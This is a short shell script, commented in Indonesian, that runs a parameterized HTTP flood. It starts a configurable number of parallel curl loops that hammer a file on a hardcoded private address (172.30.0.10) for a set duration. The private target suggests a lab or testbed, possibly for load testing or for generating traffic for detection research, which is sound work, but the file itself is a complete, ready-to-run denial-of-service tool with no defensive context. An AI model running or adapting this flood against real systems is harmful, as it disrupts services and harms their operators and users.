#!/bin/sh
# Banjir HTTP berparameter. Env: DUR (default 20), PAR (paralel, default 12), FILE (default f8.bin).
T=172.30.0.10
DUR=${DUR:-20}
PAR=${PAR:-12}
FILE=${FILE:-f8.bin}
echo "http flood mulai $(date +%T) DUR=${DUR}s PAR=$PAR FILE=$FILE"
END=$(( $(date +%s) + DUR ))
i=0
while [ $i -lt "$PAR" ]; do
  ( while [ $(date +%s) -lt $END ]; do curl -s -o /dev/null "http://$T/$FILE"; done ) &
  i=$(( i + 1 ))
done
wait
echo "http flood selesai $(date +%T)"
